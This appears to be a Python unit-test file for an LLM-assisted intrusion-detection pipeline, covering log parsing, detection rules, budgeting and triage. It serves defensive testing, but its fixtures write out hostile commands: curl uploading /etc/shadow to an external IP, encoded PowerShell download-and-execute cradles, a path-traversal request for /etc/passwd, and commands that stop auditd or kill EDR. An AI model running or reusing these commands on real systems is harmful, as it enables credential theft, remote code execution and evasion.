from __future__ import annotations

import base64
import json
import tempfile
import threading
import time
import unittest
from collections import Counter
from pathlib import Path
from unittest import mock

from submission_agent.config import PipelineConfig, RuntimeEnv
from submission_agent.detectors.universal_rules import (
    evaluate_universal_rules,
    is_kerberoast_candidate_spn,
)
from submission_agent.graph.entity_graph import EntityCluster, ScenarioEntityGraph
from submission_agent.harness.agent_loop import (
    HarnessRunner,
    _collect_protected_lifecycle_ids,
    _maybe_compact_messages,
)
from submission_agent.harness.evidence_basket import EvidenceBasket
from submission_agent.harness.forensic_tools import ForensicToolbox
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.catalog import MODEL_CATALOG
from submission_agent.llm.client import CallOutcome, LLMResponse, OpenAICompatClient
from submission_agent.llm.cluster_prompts import render_evidence_bundle
from submission_agent.novelty.baseline import CrossScenarioBaseline
from submission_agent.parsers.registry import iter_normalized_events
from submission_agent.pipeline.base import ScenarioRunContext
from submission_agent.pipeline.id_selection import cap_physical_ids
from submission_agent.pipeline.ta_calibrator import aggregate_voted_tactics, build_semantic_ta_pool
from submission_agent.runner import run_scenarios
from submission_agent.schema import CandidateHit, NormalizedEvent, ScenarioPrediction
from submission_agent.validation import sanitize_prediction, validate_prediction


def _base_tmp() -> Path:
    p = Path(".local-output")
    p.mkdir(parents=True, exist_ok=True)
    return p


class TestV10Stage1And2(unittest.TestCase):
    def test_budget_bounds_hard_fuse_and_per_model_stream_fallback(self) -> None:
        cfg_default = PipelineConfig.load(profile="default")
        max3, adm3, fuse3 = cfg_default.effective_budget_bounds(3)
        self.assertEqual(max3, 3.0)
        self.assertAlmostEqual(adm3, 2.76, places=2)
        self.assertGreater(fuse3, adm3)
        self.assertEqual(cfg_default.effective_budget_bounds(21), (20.0, 18.8, 19.5))

        budget = BudgetTracker(
            max_budget_cny=20.0,
            total_time_limit_seconds=600.0,
            effective_budget_override=18.8,
            hard_fuse_cny=19.5,
        )
        charged = budget.settle(0.0, "glm-5.3", 0, 1_000_000, scenario_name="s1")
        self.assertTrue(budget.is_hard_fused())
        self.assertAlmostEqual(budget.scenario_spent_cny("s1"), charged, places=4)

        client = OpenAICompatClient(
            base_url="http://localhost:9999/v1",
            api_key="k",
            budget=budget,
            max_retries=1,
        )
        out_fused = client.chat_completion_outcome(
            model="deepseek-v4.1-flash",
            messages=[{"role": "user", "content": "hi"}],
            reasoning_effort="low",
        )
        self.assertIsNone(out_fused.response)
        self.assertEqual(out_fused.error, "global_budget_exhausted")

        budget_ok = BudgetTracker(max_budget_cny=3.0, total_time_limit_seconds=600.0)
        client2 = OpenAICompatClient(
            base_url="http://localhost:9999/v1",
            api_key="k",
            budget=budget_ok,
            max_retries=0,
        )
        seen_payloads: list[dict[str, object]] = []

        class _FakeResp:
            def __init__(self, body: bytes) -> None:
                self._body = body

            def __enter__(self) -> _FakeResp:
                return self

            def __exit__(self, *args: object) -> None:
                return None

            def read(self) -> bytes:
                return self._body

        import io
        import urllib.error

        def _fake_urlopen(req: object, timeout: float = 10.0) -> object:
            del timeout
            raw = getattr(req, "data", b"{}")
            payload = json.loads(raw.decode("utf-8"))
            seen_payloads.append(payload)
            if payload.get("model") == "glm-5.3-flash" and "stream_options" in payload:
                raise urllib.error.HTTPError(
                    "http://localhost",
                    400,
                    "Bad Request",
                    {},
                    io.BytesIO(b'{"error":"stream_options unsupported"}'),
                )
            if payload.get("model") == "glm-5.3-flash" and payload.get("stream"):
                raise urllib.error.HTTPError(
                    "http://localhost",
                    400,
                    "Bad Request",
                    {},
                    io.BytesIO(b'{"error":"stream unsupported"}'),
                )
            body = json.dumps(
                {
                    "choices": [{"message": {"content": '{"verdict":"benign"}'}}],
                    "usage": {"prompt_tokens": 10, "completion_tokens": 5},
                }
            ).encode("utf-8")
            return _FakeResp(body)

        with mock.patch("urllib.request.urlopen", side_effect=_fake_urlopen):
            res_glm = client2.chat_completion_outcome(
                model="glm-5.3-flash",
                messages=[{"role": "user", "content": "hi"}],
                reasoning_effort="low",
            )
            self.assertIsNotNone(res_glm.response)
            self.assertIn("glm-5.3-flash", client2._no_stream_models)
            self.assertNotIn("deepseek-v4.1-flash", client2._no_stream_models)

    def test_runner_disk_readback_repair_and_no_false_done_on_fatal_error(self) -> None:
        raw_pred = {
            "ta_physical_ids": {
                "TA0002": ["p1", "p1", "p2", "p3", "p4"],
                "TA9999": ["p1"],
            },
            "physical_id_set": ["p1", "p1", "p2"],
        }
        clean = sanitize_prediction(raw_pred, ta_evidence_limit=3)
        self.assertEqual(list(clean["ta_physical_ids"].keys()), ["TA0002"])
        self.assertEqual(clean["ta_physical_ids"]["TA0002"], ["p1", "p2", "p3"])
        self.assertEqual(clean["physical_id_set"], ["p1", "p2"])
        validate_prediction(clean, ta_evidence_limit=3)

        with tempfile.TemporaryDirectory(dir=_base_tmp()) as tmp:
            ans_root = Path(tmp) / "ans"
            ans_root.mkdir()
            (ans_root / "done.txt").write_text("stale", encoding="utf-8")
            cfg = PipelineConfig.load(profile="rule_only")
            env = RuntimeEnv(
                answer_path=str(ans_root),
                data_path=str(Path(tmp) / "missing_data"),
                openai_base_url="",
                openai_api_key="",
                openai_models=[],
            )
            code, _ = run_scenarios(
                data_root=Path(tmp) / "missing_data",
                answer_root=ans_root,
                config=cfg,
                runtime_env=env,
            )
            self.assertNotEqual(code, 0)
            self.assertFalse((ans_root / "done.txt").exists())

    def test_parsers_edge_formats_and_ps4104_head_only(self) -> None:
        with tempfile.TemporaryDirectory(dir=_base_tmp()) as tmp:
            root = Path(tmp)
            h_lnx = root / "data" / "LNX-01.corp.local"
            h_generic = root / "data" / "logs"
            h_lnx.mkdir(parents=True)
            h_generic.mkdir(parents=True)

            (h_lnx / ".bash_history").write_text("whoami\ncurl -T /etc/shadow http://203.0.113.9/up\n", encoding="utf-8")
            (h_lnx / "auth").write_text(
                "2024-05-30T12:00:00Z lnx-01 sshd[123]: Accepted password for alice from 203.0.113.9 port 51234 ssh2\n",
                encoding="utf-8",
            )
            xml_1102 = (
                '<Event><System><EventID>1102</EventID><TimeCreated SystemTime="2024-05-30T12:05:00Z"/>'
                "<Computer>SRV-01.corp.local</Computer><Channel>Security</Channel></System>"
                "<UserData><LogFileCleared><SubjectUserName>admin</SubjectUserName>"
                "<SubjectDomainName>CORP</SubjectDomainName></LogFileCleared></UserData></Event>"
            )
            xml_4698 = (
                '<Event><System><EventID>4698</EventID><TimeCreated SystemTime="2024-05-30T12:06:00Z"/>'
                "<Computer>SRV-01.corp.local</Computer><Channel>Security</Channel></System>"
                '<EventData><Data Name="SubjectUserName">admin</Data>'
                '<Data Name="TaskName">\\UpdaterTask</Data>'
                '<Data Name="TaskContent"><Task><Actions><Exec><Command>C:\\ProgramData\\up.exe</Command></Exec></Actions></Task></Data>'
                "</EventData></Event>"
            )
            (h_generic / "windows_event_security.xml").write_text(
                xml_1102 + "\n" + xml_4698 + "\n",
                encoding="utf-8",
            )
            ecar_mod = {
                "timestamp": "1717070400000",
                "hostname": "SRV-01.corp.local",
                "object": "MODULE",
                "action": "LOAD",
                "actorID": "actor-1",
                "objectID": "mod-1",
                "pid": 400,
                "properties": {"module_path": r"C:\Users\alice\AppData\Local\evil.dll"},
            }
            (h_generic / "ecar.json").write_text(json.dumps(ecar_mod) + "\n", encoding="utf-8")
            ps_f1 = (
                '<Event><System><EventID>4104</EventID><TimeCreated SystemTime="2024-05-30T12:07:00Z"/>'
                "<Computer>SRV-01.corp.local</Computer><Channel>Microsoft-Windows-PowerShell/Operational</Channel></System>"
                '<EventData><Data Name="ScriptBlockId">sb-1</Data><Data Name="MessageNumber">1</Data>'
                '<Data Name="MessageTotal">2</Data><Data Name="ScriptBlockText">Invoke-Expression </Data></EventData></Event>'
            )
            ps_f2 = (
                '<Event><System><EventID>4104</EventID><TimeCreated SystemTime="2024-05-30T12:07:01Z"/>'
                "<Computer>SRV-01.corp.local</Computer><Channel>Microsoft-Windows-PowerShell/Operational</Channel></System>"
                '<EventData><Data Name="ScriptBlockId">sb-1</Data><Data Name="MessageNumber">2</Data>'
                '<Data Name="MessageTotal">2</Data><Data Name="ScriptBlockText">(New-Object Net.WebClient).DownloadString("http://203.0.113.9/a")</Data></EventData></Event>'
            )
            (h_generic / "powershell.xml").write_text(ps_f1 + "\n" + ps_f2 + "\n", encoding="utf-8")

            idx = {
                "b1": {"filepath": "data/LNX-01.corp.local/.bash_history", "linenumber": 1},
                "b2": {"filepath": "data/LNX-01.corp.local/.bash_history", "linenumber": 2},
                "s1": {"filepath": "data/LNX-01.corp.local/auth", "linenumber": 1},
                "x1": {"filepath": "data/logs/windows_event_security.xml", "linenumber": 1},
                "x2": {"filepath": "data/logs/windows_event_security.xml", "linenumber": 2},
                "e1": {"filepath": "data/logs/ecar.json", "linenumber": 1},
                "p1": {"filepath": "data/logs/powershell.xml", "linenumber": 1},
                "p2": {"filepath": "data/logs/powershell.xml", "linenumber": 2},
            }
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")

            evs = {ev.physical_id: ev for ev in iter_normalized_events(idx_path, root / "data")}
            self.assertEqual(evs["b2"].source_type, "bash_history")
            self.assertEqual(evs["s1"].source_type, "syslog")
            self.assertEqual(evs["s1"].extra.get("auth_outcome"), "accepted")
            self.assertEqual(evs["x1"].host, "srv-01")
            self.assertEqual(evs["x1"].user, "admin")
            self.assertIn("C:\\ProgramData\\up.exe", str(evs["x2"].extra.get("TaskContent", "")))
            self.assertEqual(evs["e1"].image_path, "")
            self.assertEqual(evs["e1"].target_path, r"C:\Users\alice\AppData\Local\evil.dll")
            self.assertIsNotNone(evs["e1"].timestamp)
            self.assertTrue(evs["p1"].extra.get("script_block_assembled"))
            self.assertTrue(evs["p2"].extra.get("script_block_continuation"))
            self.assertTrue(evaluate_universal_rules(evs["p1"]))
            self.assertEqual(evaluate_universal_rules(evs["p2"]), [])

            dirty_conn = NormalizedEvent(
                "z1",
                "f",
                1,
                "zeek_conn",
                host="sensor",
                event_type="zeek:conn",
                dst_ip="203.0.113.9",
                extra={"orig_bytes": "-"},
            )
            self.assertEqual(evaluate_universal_rules(dirty_conn), [])

    def test_baseline_modality_df_and_strict_monotonicity(self) -> None:
        b = CrossScenarioBaseline(
            num_online_scenarios=21,
            num_prior_scenarios=0,
            online_df=Counter({"lnx_cron": 6}),
            online_total=Counter({"lnx_cron": 60}),
            online_image_df=Counter({"common_bin": 4, "rare_bin": 3}),
            modality_online_df=Counter({"linux": 6, "win_ep": 15}),
            per_scenario_counts={"s1": {"lnx_cron": 5}},
            per_scenario_images={"s1": {"common_bin", "rare_bin"}},
            per_scenario_image_counts={"s1": {"common_bin": 18, "rare_bin": 2}},
            per_scenario_modalities={"s1": {"linux"}},
        )
        self.assertTrue(b.should_suppress_rule("s1", "lnx_cron", source_family="linux"))
        self.assertEqual(b.novelty_score("s1", "lnx_cron", source_family="linux"), 0.0)
        self.assertFalse(b.is_novel_image("s1", "common_bin"))
        self.assertTrue(b.is_novel_image("s1", "rare_bin"))

        mono = CrossScenarioBaseline(num_online_scenarios=21, num_prior_scenarios=3)
        for other_df in range(0, 12):
            h = f"tpl_{other_df}"
            mono.online_df[h] = other_df + 1
            mono.online_total[h] = max(1, other_df * 2 + 1)
            mono.per_scenario_counts["s1"] = {h: 1}
            prev = 10.0
            for lcnt in (1, 2, 3, 4, 8, 9, 12, 16, 20, 25, 30, 50):
                cur = mono.novelty_score("s1", h, local_count=lcnt)
                self.assertLessEqual(cur, prev, f"non-monotonic at other_df={other_df}, lcnt={lcnt}: {cur} > {prev}")
                prev = cur

        for lcnt in (1, 2, 4, 8, 12, 20, 30):
            prev = 10.0
            for other_df in range(0, 12):
                h = f"df_{other_df}"
                mono.online_df[h] = other_df + 1
                mono.online_total[h] = other_df * 2 + lcnt
                mono.per_scenario_counts["s1"] = {h: lcnt}
                cur = mono.novelty_score("s1", h, local_count=lcnt)
                self.assertLessEqual(cur, prev, f"non-monotonic across other_df={other_df} at lcnt={lcnt}")
                prev = cur

    def test_stage2_rules_and_rare_ext_ip_semantics(self) -> None:
        self.assertFalse(is_kerberoast_candidate_spn("cifs/dc01.corp.local", "alice"))
        self.assertFalse(is_kerberoast_candidate_spn("krbtgt", "alice"))
        self.assertFalse(is_kerberoast_candidate_spn("WKS01$", "alice"))
        self.assertTrue(is_kerberoast_candidate_spn("MSSQLSvc/sql01.corp.local:1433", "alice"))

        ev_lsass_hit = NormalizedEvent(
            "l1", "f", 1, "sysmon", host="wks1", event_type="Sysmon:10", target_path=r"C:\Windows\System32\lsass.exe", extra={"GrantedAccess": "0x1010"}
        )
        ev_lsass_safe = NormalizedEvent(
            "l2", "f", 2, "sysmon", host="wks1", event_type="Sysmon:10", target_path=r"C:\Windows\System32\lsass.exe", extra={"GrantedAccess": "0x1000"}
        )
        self.assertIn("CRED_LSASS_ACCESS", [h.rule_id for h in evaluate_universal_rules(ev_lsass_hit)])
        self.assertNotIn("CRED_LSASS_ACCESS", [h.rule_id for h in evaluate_universal_rules(ev_lsass_safe)])

        b64 = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/p')".encode("utf-16-le")).decode()
        ev_pwsh = NormalizedEvent("pw1", "f", 1, "ecar", host="wks1", event_type="eCAR:PROCESS:CREATE", image_path="/usr/bin/pwsh", command_line=f"pwsh -ec {b64}")
        self.assertIn("EXEC_PS_ENCODED", [h.rule_id for h in evaluate_universal_rules(ev_pwsh)])

        ev_web = NormalizedEvent(
            "w1",
            "f",
            1,
            "web_access",
            host="web1",
            event_type="web:GET",
            src_ip="203.0.113.9",
            url="/app?q=%252e%252e%252f%252e%252e%252fetc%252fpasswd",
        )
        self.assertIn("INIT_WEB_EXPLOIT_OR_SHELL", [h.rule_id for h in evaluate_universal_rules(ev_web)])

        ev_ws = NormalizedEvent("ws1", "f", 1, "sysmon", host="web1", event_type="Sysmon:11", target_path=r"C:\inetpub\wwwroot\shell.aspx")
        self.assertIn("PERSIST_WEBSHELL_DROP", [h.rule_id for h in evaluate_universal_rules(ev_ws)])

        ev_ext4624 = NormalizedEvent("lg1", "f", 1, "win_security", host="srv1", event_type="WinSec:4624", src_ip="203.0.113.9", extra={"LogonType": "10"})
        self.assertIn("INIT_EXT_WIN_LOGON", [h.rule_id for h in evaluate_universal_rules(ev_ext4624)])

        g = ScenarioEntityGraph("t")
        g.ext_ip_total_hits["203.0.113.77"] = 200
        g.ext_ip_hosts["203.0.113.77"] = {"wks1"}
        g.ext_ip_procs["203.0.113.77"] = {"implant.exe"}
        self.assertTrue(g.is_rare_ext_ip("203.0.113.77"))

        g.ext_ip_total_hits["198.51.100.88"] = 3
        g.ext_ip_hosts["198.51.100.88"] = {"wks1", "wks2", "wks3"}
        g.ext_ip_procs["198.51.100.88"] = {"chrome.exe"}
        self.assertFalse(g.is_rare_ext_ip("198.51.100.88"))


class TestV10Stage3And4(unittest.TestCase):
    def test_stage3_tools_bundle_quota_and_cap_extra_priority(self) -> None:
        g = ScenarioEntityGraph("s3")
        g.baseline = CrossScenarioBaseline(
            num_online_scenarios=10,
            online_image_df=Counter(),
            per_scenario_images={"s3": set()},
        )
        clusters: list[EntityCluster] = []
        idx_n = 1
        for ci in range(1, 9):
            c_pids: list[str] = []
            for j in range(20):
                pid = f"p-{idx_n:03d}"
                idx_n += 1
                c_pids.append(pid)
                g.events[pid] = NormalizedEvent(
                    pid,
                    "f",
                    idx_n,
                    "ecar" if j % 2 == 0 else "sysmon",
                    timestamp=1000.0 + idx_n * 60.0,
                    host=f"wks-{ci}",
                    pid=str(100 + ci),
                    event_type="eCAR:PROCESS:CREATE" if j == 0 else "eCAR:FILE:WRITE",
                    image_path=r"C:\Temp\agent.exe",
                    target_path=r"C:\Temp\drop.dll",
                )
            c = EntityCluster(
                cluster_id=f"C{ci:03d}",
                hosts=[f"wks-{ci}"],
                start_ts=1000.0,
                end_ts=2000.0,
                score=5.0 - ci * 0.1,
                event_ids=c_pids,
                seed_ids=c_pids[:1],
                max_rule_score=0.90 if ci == 1 else 0.50,
                modalities=["ecar", "sysmon"],
                card_summary=f"[C{ci:03d}] test",
            )
            clusters.append(c)
            g.clusters.append(c)
            g.cluster_by_id[c.cluster_id] = c

        extra_pids: list[str] = []
        for ei in range(1, 6):
            pid = f"ex-{ei}"
            extra_pids.append(pid)
            g.events[pid] = NormalizedEvent(
                pid, "f", 500 + ei, "ecar", timestamp=3000.0 + ei, host="wks-1", event_type="eCAR:FILE:CREATE", target_path=r"C:\Temp\drop.dll"
            )
            g.file_write_events_by_path[("wks-1", "c:/temp/drop.dll")].append((3000.0 + ei, pid))

        basket = EvidenceBasket(g)
        toolbox = ForensicToolbox(g, basket)
        bundle = render_evidence_bundle(
            graph=g,
            basket=basket,
            confirmed_clusters=clusters,
            extra_pids=extra_pids,
            excluded_pids=set(),
            pid_to_clusters=toolbox.pid_to_clusters,
            max_events=180,
        )
        for ci in range(1, 9):
            self.assertIn(f"=== CLUSTER C{ci:03d}", bundle)
        for ei in range(1, 6):
            self.assertIn(f"ex-{ei}", str([basket.alias_to_pid[a] for a in basket.alias_to_pid]))
        self.assertIn("=== EXTRA INCLUDED EVENTS (5/5)", bundle)

        bl_out, _, _ = toolbox.get_entity_baseline(image_path=r"C:\Temp\agent.exe")
        self.assertIn("periodic/scheduled-like", bl_out)
        self.assertIn("online_scenarios=10", bl_out)

        g.events["exec-drop"] = NormalizedEvent(
            "exec-drop", "f", 900, "sysmon", timestamp=3050.0, host="wks-1", event_type="Sysmon:1", image_path=r"C:\Temp\drop.dll"
        )
        alias_drop = basket.register_event("exec-drop", is_discovery=False)
        exp_out, _, _ = toolbox.expand_event_context(alias=alias_drop)
        self.assertIn("ex-5", [basket.alias_to_pid[a] for a in basket.alias_to_pid if a in exp_out])

        zeek_dns = NormalizedEvent("z-dns", "f", 999, "zeek_dns", host="sensor", event_type="zeek:dns", domain="cdn.example.com")
        g.events["z-dns"] = zeek_dns
        clusters[0].event_ids.append("z-dns")
        protected = _collect_protected_lifecycle_ids(g, [clusters[0]])
        self.assertNotIn("z-dns", protected)

        capped = cap_physical_ids(
            graph=g,
            clusters=clusters,
            excluded_pids=set(),
            extra_ids=extra_pids,
            must_keep_ids=[],
            max_physical_ids=100,
            apply_cohesion=False,
        )
        self.assertEqual(len(capped), 100)
        for ep in extra_pids:
            self.assertIn(ep, capped)

        msgs = [
            {"role": "system", "content": "sys"},
            {"role": "user", "content": "init"},
            {"role": "assistant", "content": '{"calls":[]}'},
            {"role": "user", "content": "<TOOL_OUTPUT>\ninspect_cluster(C001)\n  E1 | keep this cited line\n" + ("  E99 | filler noise line\n" * 80) + "\n</TOOL_OUTPUT>"},
            {"role": "assistant", "content": '{"draft_tactics":[{"evidence_aliases":["E1"]}]}'},
            {"role": "user", "content": "u2"},
            {"role": "assistant", "content": "a2"},
            {"role": "user", "content": "u3"},
            {"role": "assistant", "content": "a3"},
        ]
        _maybe_compact_messages(msgs, max_chars=500)
        self.assertIn("E1 | keep this cited line", msgs[3]["content"])

    def test_stage4_symmetric_ta_gate_ping_t_and_adjudicator_high(self) -> None:
        events = {
            "p1": NormalizedEvent("p1", "f", 1, "ecar", timestamp=100.0, host="h1", event_type="eCAR:PROCESS:CREATE", command_line="ping -t 10.0.0.1"),
            "p2": NormalizedEvent("p2", "f", 2, "ecar", timestamp=110.0, host="h1", event_type="eCAR:PROCESS:CREATE", command_line="systemctl stop nginx"),
            "p3": NormalizedEvent("p3", "f", 3, "ecar", timestamp=120.0, host="h1", event_type="eCAR:PROCESS:CREATE", command_line="systemctl stop auditd"),
            "p4": NormalizedEvent("p4", "f", 4, "ecar", timestamp=130.0, host="h1", event_type="eCAR:PROCESS:CREATE", command_line="custom_edr_killer --off"),
        }
        pool = build_semantic_ta_pool(["p1", "p2", "p3", "p4"], events_by_id=events, rule_hits_by_id={})
        self.assertNotIn("p1", pool.get("TA0010", []))
        self.assertNotIn("p2", pool.get("TA0112", []))
        self.assertIn("p3", pool.get("TA0112", []))

        alias_map = {"E1": "p1", "E2": "p2", "E3": "p3", "E4": "p4"}
        no_ev_ta5 = [{"ta": "TA0005", "confidence": 0.90, "evidence_aliases": []}]
        focused_ta40 = [{"ta": "TA0040", "confidence": 0.88, "evidence_aliases": ["E4"]}]
        empty_s: list[dict[str, object]] = []
        voted = aggregate_voted_tactics(
            [no_ev_ta5 + focused_ta40, no_ev_ta5 + focused_ta40, no_ev_ta5 + focused_ta40, empty_s, empty_s],
            alias_to_pid=alias_map,
            confirmed_ids=["p1", "p2", "p3", "p4"],
            events_by_id=events,
            rule_hits_by_id={},
        )
        self.assertNotIn("TA0005", voted)
        self.assertEqual(voted.get("TA0040"), ["p4"])

        g = ScenarioEntityGraph("adj_test")
        for i in range(1, 7):
            pid = f"pr-{i:03d}"
            g.events[pid] = NormalizedEvent(pid, "f", i, "ecar", timestamp=100.0 + i, host="wks-1", event_type="eCAR:PROCESS:CREATE", command_line="cmd.exe")
            c = EntityCluster(
                cluster_id=f"C{i:03d}",
                hosts=["wks-1"],
                start_ts=100.0 + i,
                end_ts=100.0 + i,
                score=5.0 - i * 0.2,
                event_ids=[pid],
                seed_ids=[pid],
                max_rule_score=0.92 if i == 1 else 0.2,
                has_novel_image=(i == 1),
                modalities=["ecar", "sysmon"] if i == 1 else ["ecar"],
                card_summary=f"[C{i:03d}] test",
            )
            g.clusters.append(c)
            g.cluster_by_id[c.cluster_id] = c
        g.rule_hits_by_id["pr-001"] = [CandidateHit("pr-001", "u", "EXEC_PS_ENCODED", 0.92, ("TA0002",))]

        budget = BudgetTracker(max_budget_cny=3.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget)
        cfg = PipelineConfig.load(profile="default")
        env = RuntimeEnv(
            answer_path="mock",
            data_path="mock",
            openai_base_url="http://localhost:9999/v1",
            openai_api_key="k",
            openai_models=["deepseek-v4.1-flash"],
        )
        ctx = ScenarioRunContext(
            scenario_name="adj_test",
            index_path=Path("x"),
            data_dir=Path("y"),
            config=cfg,
            runtime_env=env,
            budget=budget,
            llm_client=client,
            scenario_budget_cny=1.0,
            scenario_time_limit_seconds=300.0,
        )
        runner = HarnessRunner(
            ctx=ctx,
            graph=g,
            tier=1,
            ta_limit=3,
            max_physical_ids=260,
            max_clusters=6,
            max_events=2,
            min_time_for_llm=20.0,
            scenario_deadline=time.monotonic() + 300.0,
        )
        inv_efforts: list[str] = []
        inv_turn = 0
        lock = threading.Lock()

        def _dispatch(**kwargs: object) -> CallOutcome:
            nonlocal inv_turn
            effort = str(kwargs.get("reasoning_effort", ""))
            msgs = kwargs.get("messages")
            sys_txt = str(msgs[0]["content"]) if isinstance(msgs, list) and msgs else ""
            with lock:
                if "first-pass incident triage" in sys_txt:
                    d: dict[str, object] = {"verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.9}
                elif "adversarial DFIR precision reviewer" in sys_txt:
                    d = {"action": "verdict", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.9}
                elif "tactic classification specialist" in sys_txt:
                    d = {"tactics": [{"ta": "TA0002", "confidence": 0.95, "evidence_aliases": ["E1"]}]}
                else:
                    inv_efforts.append(effort)
                    inv_turn += 1
                    if inv_turn <= 3:
                        d = {"action": "query", "calls": [{"tool": "inspect_cluster", "args": {"cluster_id": f"C00{inv_turn}"}}]}
                    else:
                        d = {"action": "finalize", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.95}
            return CallOutcome(response=LLMResponse(json.dumps(d), "deepseek-v4.1-flash", effort or "low", 100, 30, 0.002, d))

        with mock.patch.object(client, "chat_completion_outcome", side_effect=_dispatch):
            pred, _, _ = runner.run()
        self.assertIsInstance(pred, ScenarioPrediction)
        assert pred is not None
        self.assertEqual(pred.physical_id_set, ["pr-001"])
        self.assertIn("high", inv_efforts)

    def test_official_catalog_exact_five_models_and_system_bin_write_ta0005_only(self) -> None:
        self.assertEqual(
            set(MODEL_CATALOG.keys()),
            {"deepseek-v4.1-flash", "glm-5.3-flash", "glm-5.3", "hy4-flash", "hy4"},
        )
        ev = NormalizedEvent(
            physical_id="pr-w1",
            filepath="data/web-01/sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            event_type="Sysmon:11",
            host="web-01",
            image_path=r"C:\Windows\System32\cmd.exe",
            target_path=r"C:\Windows\ADFS\version.dll",
        )
        hits = evaluate_universal_rules(ev)
        sys_hits = [h for h in hits if h.rule_id == "EVASION_SYSTEM_BIN_WRITE"]
        self.assertEqual(len(sys_hits), 1)
        self.assertEqual(sys_hits[0].tactics, ("TA0005",))

    def test_selective_sysmon7_preserves_delayed_syslib_pair_and_caps_unfiltered_flood(self) -> None:
        from submission_agent.graph.entity_graph import ProcessNode

        g = ScenarioEntityGraph(scenario_name="s-mod")
        p_sel = ProcessNode(
            key="p-sel",
            host="web-01",
            image=r"C:\Windows\ADFS\ServiceHost.exe",
            create_ts=1000.0,
            create_ids=["pr-c1"],
        )
        ev_s7 = NormalizedEvent(
            physical_id="pr-s7",
            filepath="data/web-01/sysmon.xml",
            linenumber=2,
            source_type="sysmon",
            event_type="Sysmon:7",
            host="web-01",
            timestamp=1040.0,
            target_path=r"C:\Windows\System32\mscoreei.dll",
        )
        ev_ecar_pair = NormalizedEvent(
            physical_id="pr-ecar-pair",
            filepath="data/web-01/ecar.json",
            linenumber=2,
            source_type="ecar",
            event_type="eCAR:MODULE:LOAD",
            host="web-01",
            timestamp=1040.1,
            target_path=r"C:\Windows\System32\mscoreei.dll",
        )
        ev_ecar_noise = NormalizedEvent(
            physical_id="pr-ecar-noise",
            filepath="data/web-01/ecar.json",
            linenumber=3,
            source_type="ecar",
            event_type="eCAR:MODULE:LOAD",
            host="web-01",
            timestamp=4000.0,
            target_path=r"C:\Windows\System32\gdi32.dll",
        )
        p_sel.module_events = [ev_s7, ev_ecar_pair, ev_ecar_noise]
        p_sel.sysmon7_targets = {"c:/windows/system32/mscoreei.dll"}
        g.procs["p-sel"] = p_sel
        for ev in (ev_s7, ev_ecar_pair, ev_ecar_noise):
            g.events[ev.physical_id] = ev
        g.events["pr-c1"] = NormalizedEvent(
            physical_id="pr-c1",
            filepath="data/web-01/sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            event_type="Sysmon:1",
            host="web-01",
            timestamp=1000.0,
            image_path=r"C:\Windows\ADFS\ServiceHost.exe",
        )
        kept_sel = set(g._collect_process_events(p_sel))
        self.assertIn("pr-s7", kept_sel)
        self.assertIn("pr-ecar-pair", kept_sel)
        self.assertNotIn("pr-ecar-noise", kept_sel)

        p_flood = ProcessNode(
            key="p-flood",
            host="web-01",
            image=r"C:\Windows\System32\svchost.exe",
            create_ts=2000.0,
            create_ids=["pr-c2"],
        )
        g.events["pr-c2"] = NormalizedEvent(
            physical_id="pr-c2",
            filepath="data/web-01/sysmon.xml",
            linenumber=10,
            source_type="sysmon",
            event_type="Sysmon:1",
            host="web-01",
            timestamp=2000.0,
            image_path=r"C:\Windows\System32\svchost.exe",
        )
        for i in range(12):
            mev = NormalizedEvent(
                physical_id=f"pr-fl-{i}",
                filepath="data/web-01/sysmon.xml",
                linenumber=20 + i,
                source_type="sysmon",
                event_type="Sysmon:7",
                host="web-01",
                timestamp=2050.0 + i,
                target_path=rf"C:\Windows\System32\lib{i}.dll",
            )
            p_flood.module_events.append(mev)
            p_flood.sysmon7_targets.add(f"c:/windows/system32/lib{i}.dll")
            g.events[mev.physical_id] = mev
        g.procs["p-flood"] = p_flood
        kept_flood = set(g._collect_process_events(p_flood))
        self.assertEqual(kept_flood & {f"pr-fl-{i}" for i in range(12)}, set())


if __name__ == "__main__":
    unittest.main()
